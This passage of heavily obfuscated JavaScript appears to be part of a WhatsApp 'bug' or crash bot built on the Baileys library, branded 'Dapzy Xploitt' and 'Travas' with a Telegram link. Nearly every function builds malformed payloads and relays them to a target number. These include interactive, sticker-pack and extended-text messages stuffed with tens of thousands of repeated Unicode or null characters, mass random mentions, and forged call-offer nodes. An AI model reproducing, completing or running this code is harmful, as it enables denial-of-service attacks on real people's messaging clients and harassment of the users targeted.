                  background: _0x4f880d.WxXDl(
                    "#",
                    Math.floor(_0x4f880d.ILNRZ(Math.random(), 0xffffff))
                      .toString(0x10)
                      .padStart(0x6, _0x4f880d.MzhWc),
                  ),
                },
              ),
              _0x308dec = {};
            _0x308dec.message = _0x1d6542.message;
            const _0x17eba3 = {};
            ((_0x17eba3.groupStatusMessageV2 = _0x308dec),
              await _0x15b476.relayMessage(_0x497afd, _0x17eba3, {
                messageId: _0x1d6542.key["id"],
                participant: { jid: _0x497afd },
              }));
          }
        } catch (_0x41efd2) {
          if (_0x4f880d.yxikM(_0x4f880d.eAWZM, _0x4f880d.PYwmg))
            console.error(_0x4f880d.qkjlK, _0x41efd2);
          else {
            const _0x343890 = {};
            _0x343890.text = "ㅤ";
            const _0x3cfa38 = {};
            _0x3cfa38.text = "ㅤㅤ";
            const _0x3c6b91 = {};
            ((_0x3c6b91.showMmDisclosure = !![]),
              _0x2c9d8c.push({
                body: _0x43722d.Message.InteractiveMessage.Body.fromObject(
                  _0x343890,
                ),
                footer:
                  _0x3b0e64.Message.InteractiveMessage.Footer.fromObject(
                    _0x3cfa38,
                  ),
                header: _0x3a3ee2.Message.InteractiveMessage.Header.fromObject({
                  title: AvSANE.QiDZg(AvSANE.dRoYt, "\u0000".repeat(0xea60)),
                  hasMediaAttachment: !![],
                  imageMessage: {
                    url: AvSANE.uRlTe,
                    mimetype: AvSANE.FpPDp,
                    fileSha256: AvSANE.skcZK,
                    fileLength: AvSANE.XoYTh,
                    height: 0x400,
                    width: 0x400,
                    mediaKey: AvSANE.RjllD,
                    fileEncSha256: AvSANE.QRNnZ,
                    directPath: AvSANE.CvEsi,
                    mediaKeyTimestamp: AvSANE.EXqry,
                    jpegThumbnail: AvSANE.vlymu,
                    contextInfo: {
                      disappearingMode: {
                        initiator: AvSANE.QztrA,
                        trigger: AvSANE.vXJAi,
                      },
                      dataSharingContext: _0x3c6b91,
                      pairedMediaType: AvSANE.yjqup,
                      statusSourceType: AvSANE.qoisC,
                      expiration: 0x260d,
                      ephemeralSettingTimestamp: 0x260d,
                      entryPointConversionSource: AvSANE.tbIAA,
                      entryPointConversionApp: AvSANE.zkeHj,
                      entryPointConversionDelaySeconds: 0x260e,
                    },
                    scansSidecar: AvSANE.xurOM,
                    scanLengths: [0x3117, 0xa88f, 0x533c, 0x7a34],
                    midQualityFileSha256: AvSANE.Jopsa,
                  },
                }),
                nativeFlowMessage:
                  _0x5b1a01.Message.InteractiveMessage.NativeFlowMessage.fromObject(
                    {
                      messageParamsJson: _0x9adc2f.stringify({
                        limited_time_offer: {
                          text: "꦳".repeat(0x1f4),
                          url: AvSANE.Eqvzl,
                          copy_code: AvSANE.gnJQM,
                          expiration_time: AvSANE.YrRql(_0x15680e.now(), 0x3e7),
                        },
                      }),
                    },
                  ),
              }));
          }
        }
    }
    async function _0x4a5363(_0x151cdd) {
      const _0x529e9f = _0x335bb6;
      if (_0x4f880d.pMHPh(_0x4f880d.JQKPo, _0x4f880d.jiyMx)) {
        console.log(chalk.red(_0x4f880d.HiSLg));
        const _0x5d1af7 = {};
        _0x5d1af7.length = 0x76c;
        const _0x36ee3a = {};
        ((_0x36ee3a.messageId = null),
          _0x15b476.relayMessage(
            _0x151cdd,
            {
              extendedTextMessage: {
                text: _0x4f880d.iOuDU(
                  "[ ! ] Dapzy Xploitt 𖥂",
                  "ꦽꦂ".repeat(0x15f90),
                ),
                contextInfo: {
                  mentionedJid: Array.from(
                    _0x5d1af7,
                    () =>
                      "1" +
                      Math.floor(Math.random() * 0x82f79cd9000) +
                      "@s.whatsapp.net",
                  ),
                  externalAdReply: {
                    title: "🎭 𝐓𝐫𝐚𝐯𝐚𝐬 𝐔𝐢 🔥",
                    body: "",
                    previewType: _0x4f880d.MozQO,
                    thumbnail: "",
                    sourceUrl: "https://t.me/DavaXploitt",
                  },
                  disappearingMode: {
                    initiator: _0x4f880d.MoSOc,
                    trigger: _0x4f880d.qtzqF,
                  },
                },
                inviteLinkGroupTypeV2: _0x4f880d.pPlqG,
              },
            },
            { participant: { jid: _0x151cdd, quoted: null } },
            _0x36ee3a,
          ));
      } else
        return _0x4f880d.zCQKe(
          _0x4f880d.vzeKH(
            _0x4f880d.mXVhk,
            _0x59f90e.now().toString(0x24).toUpperCase(),
          ),
          _0x3654a8.random().toString(0x24).substring(0x2, 0x5).toUpperCase(),
        );
    }
    async function _0x3e0257(_0x3f85ae, _0x4ea70e) {
      const _0x3ab4c4 = _0x335bb6;
      if (_0x4f880d.FXwBv(_0x4f880d.VsDAp, _0x4f880d.VsDAp))
        _0x3db74e = "\u0000".repeat(0x186a0);
      else
        try {
          if (_0x4f880d.zwFvp(_0x4f880d.eYPIb, _0x4f880d.kXcfm))
            _0x5c09d3 = _0x86e671;
          else {
            const _0x1cc93a = {};
            ((_0x1cc93a.forwardingScore = 0x270f),
              (_0x1cc93a.isForwarded = !![]),
              (_0x1cc93a.participant = _0x4f880d.SmNnF),
              (_0x1cc93a.remoteJid = _0x4f880d.gVuDF));
            const _0x10bc37 = {};
            ((_0x10bc37.name = _0x4f880d.GuzmN),
              (_0x10bc37.buttonParamsJson = ""));
            const _0x1af803 = {};
            _0x1af803.status = !![];
            const _0x26a714 = {
              viewOnceMessage: {
                message: {
                  interactiveMessage: {
                    header: {
                      title: "ោ៝".repeat(0xf618),
                      hasMediaAttachment: ![],
                    },
                    body: { text: "ꦽ".repeat(0x400) },
                    contextInfo: _0x1cc93a,
                    nativeFlowMessage: {
                      buttons: [
                        _0x10bc37,
                        {
                          name: _0x4f880d.WzFsZ,
                          buttonParamsJson: JSON.stringify(_0x1af803),
                        },
                      ],
                      messageParamsJson: "{}",
                    },
                  },
                },
              },
            };
            await _0x3f85ae.relayMessage(_0x4ea70e, _0x26a714, {});
          }
        } catch (_0xa46eeb) {
          if (_0x4f880d.GfPvE(_0x4f880d.aJhgD, _0x4f880d.qaLRA))
            console.error(_0xa46eeb);
          else {
            const _0xc900f2 = {};
            _0xc900f2.text = _0x4f880d.nlaiT;
            const _0x59dd16 = {};
            ((_0x59dd16.buttons = []),
              _0x10ecdc.push({
                body: _0xc900f2,
                header: {
                  title: _0x4f880d.GJbAF(
                    _0x4f880d.nlaiT,
                    "\u0000".repeat(0xc350),
                  ),
                  hasMediaAttachment: ![],
                  imageMessage: {
                    url: _0x4f880d.ySbTS,
                    mimetype: _0x4f880d.rVLon,
                    fileSha256: _0x4f880d.CwcPi,
                    fileLength: _0x4f880d.VdFhZ,
                    height: 0x0,
                    width: 0x0,
                    mediaKey: _0x4f880d.jmLVH,
                    fileEncSha256: _0x4f880d.BelXP,
                    directPath: _0x4f880d.eNQMu,
                    mediaKeyTimestamp: _0x4f880d.RzKgS,
                    jpegThumbnail: _0x4f880d.gnWNp,
                    scansSidecar: _0x4f880d.VsgyV,
                    scanLengths: [0xf7, 0xc9, 0x49, 0x3f],
                    midQualityFileSha256: _0x4f880d.AcHru,
                  },
                },
                nativeFlowMessage: _0x59dd16,
              }));
          }
        }
    }
    async function _0x1f43f6(_0x3597ad, _0x635d06) {
      const _0x4dade3 = _0x335bb6,
        _0x2105fe = {
          xyOml: function (_0x1c2704, _0x5824e5) {
            const _0x2617af = _0x2f53;
            return _0x4f880d.tdLun(_0x1c2704, _0x5824e5);
          },
          oXkxT: _0x4f880d.CmHuw,
        };
      if (_0x4f880d.FVuPM(_0x4f880d.vFvGh, _0x4f880d.ZAVEt))
        return _0x2105fe.xyOml(_0x307b63, _0x2105fe.oXkxT);
      else {
        if (!_0x635d06.endsWith(_0x4f880d.RAuBG)) {
          if (_0x4f880d.KTvqj(_0x4f880d.rjQtA, _0x4f880d.rjQtA))
            throw new Error(_0x4f880d.AUsMD);
          else {
            _0x294b00.log("❌ Error: " + _0x3a16a6.message);
            throw _0x267795;
          }
        }
        let _0x5eaf7e = _0x635d06;
        try {
          _0x4f880d.qaimy(_0x4f880d.kSCJk, _0x4f880d.kSCJk)
            ? (_0x572a9f.log(
                _0x15aabc.bgBlue.white.bold("━━━━ ⌜ SYSTEM - PRIVATE ⌟ ━━━━"),
              ),
              _0x51c055.log(
                _0x133426
                  .bgHex(_0x4f880d.xVrkR)
                  .hex(_0x4f880d.zrtdc)
                  .bold(
                    _0x4f880d.JkZNr(
                      _0x4f880d.XUZrH(
                        _0x4f880d.WxXDl(
                          _0x4f880d.CUuLY(
                            _0x4f880d.FXIsl(
                              _0x4f880d.JkZNr(
                                " 📅 Date : " + _0x249782 + "\x20\x0a",
                                " 🕐 Time : " + _0x205bd7 + "\x20\x0a",
                              ),
                              " 💬 Message Received " +
                                ":\x20" +
                                _0x3f4fba.mtype +
                                "\x20\x0a",
                            ),
                            " 🌐 Group Name : No In Gro" + "up \n",
                          ),
                          " 🔑 Group Id : No In Group" + "\x20\x0a",
                        ),
                        " 🗣️ Sender " + ":\x20" + _0xfbcd60 + "\x20\x0a",
                      ),
                      " 👤 Recipient : " + _0x3804bd + "\x20\x0a",
                    ),
                  ),
              ))
            : (await _0x15b476.groupParticipantsUpdate(
                _0x5eaf7e,
                [_0x4f880d.TERzn],
                _0x4f880d.fEymB,
              ),
              await _0x15b476.sendPresenceUpdate(_0x4f880d.NlXaJ, _0x5eaf7e));
        } catch (_0x159971) {
          if (_0x4f880d.GfPvE(_0x4f880d.zqknS, _0x4f880d.zqknS)) {
            const _0x909fed = {
                TvPWt: function (_0x2fda26, _0x2c5674, _0x27e168) {
                  const _0x3b5538 = _0x4dade3;
                  return _0x4f880d.FkKsI(_0x2fda26, _0x2c5674, _0x27e168);
                },
              },
              _0x176ea8 = {};
            return (
              (_0x176ea8.length = _0xe02500),
              _0x289bc3.from(_0x176ea8).reduce(function (_0x5df651) {
                const _0x505d6f = _0x4dade3;
                return _0x909fed.TvPWt(
                  _0x485bc8,
                  _0x4930c8,
                  _0x909fed.TvPWt(_0xe249e2, [0xa], _0x5df651),
                );
              }, _0x55a21b)
            );
          } else {
            console.error(_0x4f880d.qkjlK, _0x159971);
            throw _0x159971;
          }
        }
      }
    }
    async function _0x1d60e8(_0x158cbb) {
      const _0x5867db = _0x335bb6,
        _0x4b507b = {
          SHloi: function (_0x461be8, _0x52c0fb) {
            const _0x50b605 = _0x2f53;
            return _0x4f880d.YAvkW(_0x461be8, _0x52c0fb);
          },
          OccfG: function (_0x25d9cd, _0x56a5a9) {
            const _0x194c9c = _0x2f53;
            return _0x4f880d.HpNYI(_0x25d9cd, _0x56a5a9);
          },
        };
      if (_0x4f880d.wFycO(_0x4f880d.qKNQp, _0x4f880d.HPXio)) {
        const _0xd37314 = {};
        ((_0xd37314.length = 0x76c),
          await _0x15b476.relayMessage(
            _0x158cbb,
            {
              stickerPackMessage: {
                stickerPackId: _0x4f880d.lywUq,
                name: _0x4f880d.ulmpW(_0x4f880d.VCyio, "ꦾ".repeat(0x9c40)),
                publisher: "ꦽ".repeat(0x4e20),
                stickers: [],
                fileLength: 0x2fe4,
                fileSha256: _0x4f880d.amSPr,
                fileEncSha256: _0x4f880d.fhoBC,
                mediaKey: _0x4f880d.fWcZN,
                directPath: _0x4f880d.PRtiF,
                height: 0x270f,
                width: 0x270f,
                mediaKeyTimestamp: _0x4f880d.ZLROk,
                isAnimated: ![],
                isAvatar: ![],
                isAiSticker: ![],
                isLottie: ![],
                emojis: ["😹", "😹", "😂", "😂"],
                contextInfo: {
                  mentionedJid: [
                    _0x4f880d.GAzqe,
                    ...Array.from(
                      _0xd37314,
                      () =>
                        "1" +
                        Math.floor(Math.random() * 0x4c4b40) +
                        "@s.whatsapp.net",
                    ),
                  ],
                  remoteJid: "X",
                  participant: _0x158cbb,
                  stanzaId: _0x4f880d.SFhWw,
                  quotedMessage: {
                    paymentInviteMessage: {
                      serviceType: 0x3,
                      expiryTimestamp: _0x4f880d.lSYMB(Date.now(), 0x6c258c00),
                    },
                  },
                },
                packDescription: "",
                trayIconFileName: _0x4f880d.JErTf,
                thumbnailDirectPath: _0x4f880d.rAejl,
                thumbnailSha256: _0x4f880d.gEXVu,
                thumbnailEncSha256: _0x4f880d.APhUN,
                thumbnailHeight: 0xfc,
                thumbnailWidth: 0xfc,
                imageDataHash: _0x4f880d.rOefM,
                stickerPackSize: _0x4f880d.IvAqO,
                stickerPackOrigin: _0x4f880d.IbuwZ,
              },
            },
            { participant: { jid: _0x158cbb } },
          ));
      } else {
        let _0x401781 = _0x4b507b.SHloi(_0x5846d3, 0x7f);
        _0x24365a >>= 0x7;
        if (_0x4b507b.OccfG(_0x21be63, 0x0)) _0x401781 |= 0x80;
        _0x28058d.push(_0x401781);
      }
    }
    async function _0x50c6d3(_0x3cc6f6) {
      const _0x470048 = _0x335bb6,
        _0x5b7a6d = {
          cBvlb: _0x4f880d.qkjlK,
          HmuNo: function (_0x2cb468, _0x4a501b) {
            const _0x379e9a = _0x470048;
            return _0x4f880d.VZQMp(_0x2cb468, _0x4a501b);
          },
          WOwyQ: function (_0x134243, _0x5bd46d) {
            const _0x2627b1 = _0x470048;
            return _0x4f880d.jaCVX(_0x134243, _0x5bd46d);
          },
          EVIzJ: _0x4f880d.MCUXb,
          Lqbea: _0x4f880d.fmKbP,
          QQeZk: _0x4f880d.thFSO,
          sZTwP: function (_0x241bf0, _0x161012) {
            const _0xb2741e = _0x470048;
            return _0x4f880d.iaWNf(_0x241bf0, _0x161012);
          },
          DbhcU: function (_0x1cd541, _0x53df4f) {
            const _0x93b1c3 = _0x470048;
            return _0x4f880d.pLsFH(_0x1cd541, _0x53df4f);
          },
          mwZRh: function (_0x1310a7, _0x1ce551) {
            const _0x5ef509 = _0x470048;
            return _0x4f880d.ofKJN(_0x1310a7, _0x1ce551);
          },
          DEvTW: function (_0x878c2e, _0x13dc38) {
            const _0x59a5b4 = _0x470048;
            return _0x4f880d.ofKJN(_0x878c2e, _0x13dc38);
          },
          EjRcq: function (_0x3d9164, _0x35dca3) {
            const _0x317b2a = _0x470048;
            return _0x4f880d.ofKJN(_0x3d9164, _0x35dca3);
          },
          dftfE: function (_0xe2fa65, _0x4c1d33) {
            const _0x220873 = _0x470048;
            return _0x4f880d.hdQTi(_0xe2fa65, _0x4c1d33);
          },
          NduKk: function (_0x434cde, _0x596a7f) {
            const _0xfaa7b = _0x470048;
            return _0x4f880d.eiEof(_0x434cde, _0x596a7f);
          },
          Tdozj: function (_0x1bb89b, _0x2b0d45) {
            const _0x3cca63 = _0x470048;
            return _0x4f880d.QTPFY(_0x1bb89b, _0x2b0d45);
          },
          nczjE: function (_0x1e5191, _0x2e4297) {
            const _0x28b02a = _0x470048;
            return _0x4f880d.YAvkW(_0x1e5191, _0x2e4297);
          },
          YmYxB: function (_0xb681aa, _0x191878) {
            const _0x2d866e = _0x470048;
            return _0x4f880d.FAVJT(_0xb681aa, _0x191878);
          },
          DnZFw: _0x4f880d.aeONh,
          YMxPg: _0x4f880d.nDOWw,
          drpJo: _0x4f880d.ljUsP,
          qVlPA: function (_0x28a293, _0x181718) {
            const _0x587811 = _0x470048;
            return _0x4f880d.fZLxx(_0x28a293, _0x181718);
          },
          oUZsk: _0x4f880d.vayKM,
          UTWjX: _0x4f880d.UeJya,
        };
      if (_0x4f880d.IGWBy(_0x4f880d.qTDBQ, _0x4f880d.qTDBQ)) {
        const {
          encodeSignedDeviceIdentity: _0x39cfdf,
          jidEncode: _0x594fa8,
          jidDecode: _0xacfc66,
          encodeWAMessage: _0xe9abe2,
          patchMessageBeforeSending: _0x3779ff,
          encodeNewsletterMessage: _0x49679e,
        } = _0x4f880d.EbtMf(require, _0x4f880d.WskNk);
        let _0xbdae99 = (
          await _0x15b476.getUSyncDevices([_0x3cc6f6], ![], ![])
        ).map(
          ({ user: _0x570d68, device: _0x4d748a }) =>
            _0x570d68 + ":" + (_0x4d748a || "") + "@s.whatsapp.net",
        );
        await _0x15b476.assertSessions(_0xbdae99);
        let _0x3511b2 = () => {
            const _0x4f7785 = _0x470048,
              _0x133c26 = {
                SMqyU: function (_0x34a1af, _0x4d0e64) {
                  const _0x5d99f9 = _0x2f53;
                  return _0x4f880d.GbOoJ(_0x34a1af, _0x4d0e64);
                },
                vEopL: function (_0x185b99, _0x254474, _0x2557c7) {
                  const _0x2b5b2c = _0x2f53;
                  return _0x4f880d.IsNfW(_0x185b99, _0x254474, _0x2557c7);
                },
                XIizx: function (_0x4c5c47, _0x5dff0d) {
                  const _0x17ecc2 = _0x2f53;
                  return _0x4f880d.BeZZP(_0x4c5c47, _0x5dff0d);
                },
                FRixP: function (_0x49d194, _0x41c5c7, _0x41218e) {
                  const _0x282288 = _0x2f53;
                  return _0x4f880d.HcmKc(_0x49d194, _0x41c5c7, _0x41218e);
                },
                ezxKY: function (_0x3fa0ab, _0x3307bc) {
                  const _0xeefbab = _0x2f53;
                  return _0x4f880d.JYhkh(_0x3fa0ab, _0x3307bc);
                },
                CUECf: _0x4f880d.aOrIO,
                Ljawg: _0x4f880d.WYqng,
                MOQTm: function (_0x552bc7, _0x2723ad) {
                  const _0x18c748 = _0x4f7785;
                  return _0x4f880d.FXwBv(_0x552bc7, _0x2723ad);
                },
                pLQwo: _0x4f880d.aYOKz,
                nmKSP: _0x4f880d.lCBKr,
                cpPWL: function (_0x446339) {
                  const _0x5ec9f6 = _0x4f7785;
                  return _0x4f880d.Rxisz(_0x446339);
                },
                ixrds: _0x4f880d.XoxtX,
              };
            if (_0x4f880d.Mltif(_0x4f880d.CNOui, _0x4f880d.CNOui)) {
              const _0x1d526a = function (_0x53d36b, _0x31f2aa) {
                const _0x5b9f04 = _0x4f7785;
                if (_0x133c26.SMqyU(_0x53d36b, 0x0)) return _0x31f2aa;
                return _0x133c26.vEopL(
                  _0x1d526a,
                  _0x133c26.XIizx(_0x53d36b, 0x1),
                  _0x133c26.vEopL(
                    _0x2e1566,
                    _0x4a6905,
                    _0x133c26.vEopL(_0x287609, [0xa], _0x31f2aa),
                  ),
                );
              };
              return _0x133c26.FRixP(_0x1d526a, _0xba48f4, _0x13f35b);
            } else {
              let _0x54cc3b = {};
              return {
                mutex(_0x5002c7, _0xf918f8) {
                  const _0x13cc46 = _0x4f7785,
                    _0x33e65e = {
                      ZUFAn: _0x5b7a6d.cBvlb,
                      rUgLE: function (_0x48c1c0, _0x3af84b) {
                        const _0xa7c78 = _0x13cc46;
                        return _0x5b7a6d.HmuNo(_0x48c1c0, _0x3af84b);
                      },
                    };
                  if (_0x5b7a6d.WOwyQ(_0x5b7a6d.EVIzJ, _0x5b7a6d.EVIzJ))
                    return (
                      (_0x54cc3b[_0x5002c7] ??= { task: Promise.resolve() }),
                      (_0x54cc3b[_0x5002c7].task = (async (_0x352abd) => {
                        const _0xd0c99e = _0x13cc46;
                        if (_0x133c26.ezxKY(_0x133c26.CUECf, _0x133c26.Ljawg))
                          _0xedd4f0.error(RPAzWx.ZUFAn, _0x5149a2);
                        else {
                          try {
                            if (
                              _0x133c26.MOQTm(_0x133c26.pLQwo, _0x133c26.nmKSP)
                            )
                              await _0x352abd;
                            else
                              return _0x33e65e.rUgLE(
                                _0x4cf648,
                                "*Syntax Er" +
                                  "or*\nE" +
                                  "xample: " +
                                  _0x57dd69 +
                                  " 628xxx",
                              );
                          } catch {}
                          return _0x133c26.cpPWL(_0xf918f8);
                        }
                      })(_0x54cc3b[_0x5002c7].task)),
                      _0x54cc3b[_0x5002c7].task
                    );
                  else _0x573f0d.error(_0x133c26.ixrds, _0x51a6a6);
                },
              };
            }
          },
          _0x321da4 = _0x4f880d.Rxisz(_0x3511b2),
          _0x59aa8d = (_0x245693) =>
            Buffer.concat([Buffer.from(_0x245693), Buffer.alloc(0x8, 0x1)]),
          _0xb5ac71 = _0x15b476.createParticipantNodes.bind(_0x15b476),
          _0x148176 = _0x15b476.encodeWAMessage?.bind(_0x15b476);
        _0x15b476.createParticipantNodes = async (
          _0x289013,
          _0x5bc0ed,
          _0x103f6b,
          _0x1b65c8,
        ) => {
          const _0x1c67ac = _0x470048,
            _0x19cfb0 = {
              bMtZB: function (_0x57f513, _0x5581a2) {
                const _0x2cbc71 = _0x2f53;
                return _0x5b7a6d.Tdozj(_0x57f513, _0x5581a2);
              },
              jhIAj: function (_0x10560a, _0x502265) {
                const _0x3697cd = _0x2f53;
                return _0x5b7a6d.nczjE(_0x10560a, _0x502265);
              },
              SEuzX: function (_0xcb00bb, _0x48925b) {
                const _0x3e0439 = _0x2f53;
                return _0x5b7a6d.YmYxB(_0xcb00bb, _0x48925b);
              },
              oUUSe: _0x5b7a6d.DnZFw,
              EYKAJ: function (_0x22ffc7, _0x42edc6) {
                const _0x3626b1 = _0x1c67ac;
                return _0x5b7a6d.DbhcU(_0x22ffc7, _0x42edc6);
              },
              TPIil: _0x5b7a6d.YMxPg,
              YUtKs: _0x5b7a6d.drpJo,
              WeBHi: function (_0x1f2e20, _0x5a8652) {
                const _0x2a4241 = _0x1c67ac;
                return _0x5b7a6d.HmuNo(_0x1f2e20, _0x5a8652);
              },
            };
          if (_0x5b7a6d.qVlPA(_0x5b7a6d.oUZsk, _0x5b7a6d.UTWjX)) {
            const _0x5dafc1 = {};
            ((_0x5dafc1.nodes = []),
              (_0x5dafc1.shouldIncludeDeviceIdentity = ![]));
            if (!_0x289013.length) return _0x5dafc1;
            let _0x38d89d = await (_0x15b476.patchMessageBeforeSending?.(
                _0x5bc0ed,
                _0x289013,
              ) ?? _0x5bc0ed),
              _0x5ab5b6 = Array.isArray(_0x38d89d)
                ? _0x38d89d
                : _0x289013.map((_0x3e610b) => ({
                    recipientJid: _0x3e610b,
                    message: _0x38d89d,
                  })),
              { id: _0xdfd2a3, lid: _0x3a8a32 } =
                _0x15b476.authState.creds["me"],
              _0x5606b5 = _0x3a8a32
                ? _0x5b7a6d.NduKk(_0xacfc66, _0x3a8a32)?.user
                : null,
              _0x1dffd4 = ![],
              _0x3ef8f9 = await Promise.all(
                _0x5ab5b6.map(
                  async ({ recipientJid: _0x35686e, message: _0x4c543e }) => {
                    const _0x4da867 = _0x1c67ac,
                      _0x4d2f84 = {
                        nEmoT: function (_0x191c9f, _0x298df5) {
                          const _0x750a15 = _0x2f53;
                          return _0x5b7a6d.HmuNo(_0x191c9f, _0x298df5);
                        },
                      };
                    if (_0x5b7a6d.WOwyQ(_0x5b7a6d.Lqbea, _0x5b7a6d.QQeZk))
                      (_0x45103e.push(
                        _0x19cfb0.bMtZB(_0x19cfb0.jhIAj(_0x39a6fd, 0x7f), 0x80),
                      ),
                        (_0x44c504 >>>= 0x7));
                    else {
                      let { user: _0x782237 } = _0x5b7a6d.sZTwP(
                          _0xacfc66,
                          _0x35686e,
                        ),
                        { user: _0x55065e } = _0x5b7a6d.sZTwP(
                          _0xacfc66,
                          _0xdfd2a3,
                        ),
                        _0xc93db8 =
                          _0x5b7a6d.DbhcU(_0x782237, _0x55065e) ||
                          _0x5b7a6d.mwZRh(_0x782237, _0x5606b5),
                        _0x19b3c8 =
                          _0x5b7a6d.DEvTW(_0x35686e, _0xdfd2a3) ||
                          _0x5b7a6d.EjRcq(_0x35686e, _0x3a8a32);
                      if (_0x5b7a6d.dftfE(_0x1b65c8, _0xc93db8) && !_0x19b3c8)
                        _0x4c543e = _0x1b65c8;
                      let _0x5897f9 = _0x5b7a6d.sZTwP(
                        _0x59aa8d,
                        _0x148176
                          ? _0x5b7a6d.HmuNo(_0x148176, _0x4c543e)
                          : _0x5b7a6d.NduKk(_0xe9abe2, _0x4c543e),
                      );
                      return _0x321da4.mutex(_0x35686e, async () => {
                        const _0x5a5490 = _0x4da867;
                        if (_0x19cfb0.SEuzX(_0x19cfb0.oUUSe, _0x19cfb0.oUUSe))
                          RAwsga.nEmoT(_0x4bd101, "0");
                        else {
                          const _0x2f614e = {};
                          ((_0x2f614e.jid = _0x35686e),
                            (_0x2f614e.data = _0x5897f9));
                          let { type: _0x5488b5, ciphertext: _0x99db09 } =
                            await _0x15b476.signalRepository.encryptMessage(
                              _0x2f614e,
                            );
                          if (_0x19cfb0.EYKAJ(_0x5488b5, _0x19cfb0.TPIil))
                            _0x1dffd4 = !![];
                          const _0x39fa42 = {};
                          _0x39fa42.jid = _0x35686e;
                          const _0x33c61b = {
                              v: "2",
                              type: _0x5488b5,
                              ..._0x103f6b,
                            },
                            _0x4abbd3 = {};
                          ((_0x4abbd3.tag = _0x19cfb0.YUtKs),
                            (_0x4abbd3.attrs = _0x33c61b),
                            (_0x4abbd3.content = _0x99db09));
                          const _0x5d56cc = {};
                          return (
                            (_0x5d56cc.tag = "to"),
                            (_0x5d56cc.attrs = _0x39fa42),
                            (_0x5d56cc.content = [_0x4abbd3]),
                            _0x5d56cc
                          );
                        }
                      });
                    }
                  },
                ),
              );
            return {
              nodes: _0x3ef8f9.filter(Boolean),
              shouldIncludeDeviceIdentity: _0x1dffd4,
            };
          } else
            return _0x19cfb0.WeBHi(
              _0x59fe5d,
              "*Syntax Er" + "or*\nE" + "xample: " + _0xfaa72c + " 628xxx",
            );
        };
        let _0x2e459f = crypto.randomBytes(0x20),
          _0x11b989 = Buffer.concat([_0x2e459f, Buffer.alloc(0x8, 0x1)]);
        const _0x4ef2ab = {};
        _0x4ef2ab.conversation = "y";
        const _0x387dd9 = {};
        _0x387dd9.count = "0";
        let { nodes: _0x22312a, shouldIncludeDeviceIdentity: _0x397c44 } =
          await _0x15b476.createParticipantNodes(
            _0xbdae99,
            _0x4ef2ab,
            _0x387dd9,
          );
        const _0x285e5e = {};
        _0x285e5e.medium = "3";
        const _0x19441d = {};
        _0x19441d.ver = "1";
        const _0x59730e = {};
        _0x59730e.keygen = "2";
        let _0x48b2b8 = {
          tag: _0x4f880d.ghpxT,
          attrs: {
            to: _0x3cc6f6,
            id: _0x15b476.generateMessageTag(),
            from: _0x15b476.user["id"],
          },
          content: [
            {
              tag: _0x4f880d.qIuRf,
              attrs: {
                "call-id": crypto
                  .randomBytes(0x10)
                  .toString(_0x4f880d.APusR)
                  .slice(0x0, 0x40)
                  .toUpperCase(),
                "call-creator": _0x15b476.user["id"],
              },
              content: [
                {
                  tag: _0x4f880d.kNxeM,
                  attrs: { enc: _0x4f880d.nnKbj, rate: _0x4f880d.lbunb },
                },
                {
                  tag: _0x4f880d.kNxeM,
                  attrs: { enc: _0x4f880d.nnKbj, rate: _0x4f880d.aQuOE },
                },
                {
                  tag: _0x4f880d.CpvOg,
                  attrs: {
                    orientation: "0",
                    screen_width: _0x4f880d.vbooX,
                    screen_height: _0x4f880d.cWORS,
                    device_orientation: "0",
                    enc: _0x4f880d.fBXRB,
                    dec: _0x4f880d.fBXRB,
                  },
                },
                { tag: _0x4f880d.YuyEK, attrs: _0x285e5e },
                {
                  tag: _0x4f880d.gvThE,
                  attrs: _0x19441d,
                  content: new Uint8Array([
                    0x1, 0x5, 0xf7, 0x9, 0xe4, 0xfa, 0x1,
                  ]),
                },
                { tag: _0x4f880d.xfDcp, attrs: _0x59730e },
                { tag: _0x4f880d.NbRzR, attrs: {}, content: _0x22312a },
                ...(_0x397c44
                  ? [
                      {
                        tag: _0x4f880d.xKFRq,
                        attrs: {},
                        content: _0x4f880d.Pvart(
                          _0x39cfdf,
                          _0x15b476.authState.creds.account,
                          !![],
                        ),
                      },
                    ]
                  : []),
              ],
            },
          ],
        };
        await _0x15b476.sendNode(_0x48b2b8);
      } else return _0x4f880d.eiEof(_0x2e29fb, "*Link group tidak valid*");
    }
    async function _0x265019(_0xde771f) {
      const _0x471372 = _0x335bb6;
      if (_0x4f880d.jaCVX(_0x4f880d.GxGJc, _0x4f880d.GxGJc))
        for (
          let _0x2e37b7 = 0x0;
          _0x4f880d.viqBn(_0x2e37b7, 0xa);
          _0x2e37b7++
        ) {
          if (_0x4f880d.yxikM(_0x4f880d.yvgNC, _0x4f880d.XYlTt)) {
            let _0x42619c = [],
              _0x5304d6 = [];
            for (
              let _0x3b210a = 0x0;
              _0x4f880d.Lyyug(_0x3b210a, 0xa);
              _0x3b210a++
            ) {
              if (_0x4f880d.XgxKJ(_0x4f880d.tHomU, _0x4f880d.CNfZj)) return;
              else
                _0x5304d6.push({
                  name: _0x4f880d.kLwOb,
                  buttonParamsJson: JSON.stringify({
                    header: "ꦽ".repeat(0x2710),
                    body: "ꦽ".repeat(0x2710),
                    flow_action: _0x4f880d.jsAJT,
                    flow_action_payload: { screen: _0x4f880d.ggiHc },
                    flow_cta: _0x4f880d.WVYul,
                    flow_id: _0x4f880d.IlNoC,
                    flow_message_version: "3",
                    flow_token: _0x4f880d.MABEO,
                  }),
                });
            }
            for (
              let _0x4ba783 = 0x0;
              _0x4f880d.QfChK(_0x4ba783, 0xa);
              _0x4ba783++
            ) {
              if (_0x4f880d.QwigU(_0x4f880d.LgIeT, _0x4f880d.LgIeT)) {
                const _0x38a974 = {};
                _0x38a974.text = _0x4f880d.nlaiT;
                const _0x332626 = {};
                ((_0x332626.buttons = []),
                  _0x42619c.push({
                    body: _0x38a974,
                    header: {
                      title: _0x4f880d.ScDBr(
                        _0x4f880d.nlaiT,
                        "\u0000".repeat(0xc350),
                      ),
                      hasMediaAttachment: ![],
                      imageMessage: {
                        url: _0x4f880d.ySbTS,
                        mimetype: _0x4f880d.rVLon,
                        fileSha256: _0x4f880d.CwcPi,
                        fileLength: _0x4f880d.VdFhZ,
                        height: 0x0,
                        width: 0x0,
                        mediaKey: _0x4f880d.jmLVH,
                        fileEncSha256: _0x4f880d.BelXP,
                        directPath: _0x4f880d.eNQMu,
                        mediaKeyTimestamp: _0x4f880d.RzKgS,
                        jpegThumbnail: _0x4f880d.gnWNp,
                        scansSidecar: _0x4f880d.VsgyV,
                        scanLengths: [0xf7, 0xc9, 0x49, 0x3f],
                        midQualityFileSha256: _0x4f880d.AcHru,
                      },
                    },
                    nativeFlowMessage: _0x332626,
                  }));
              } else
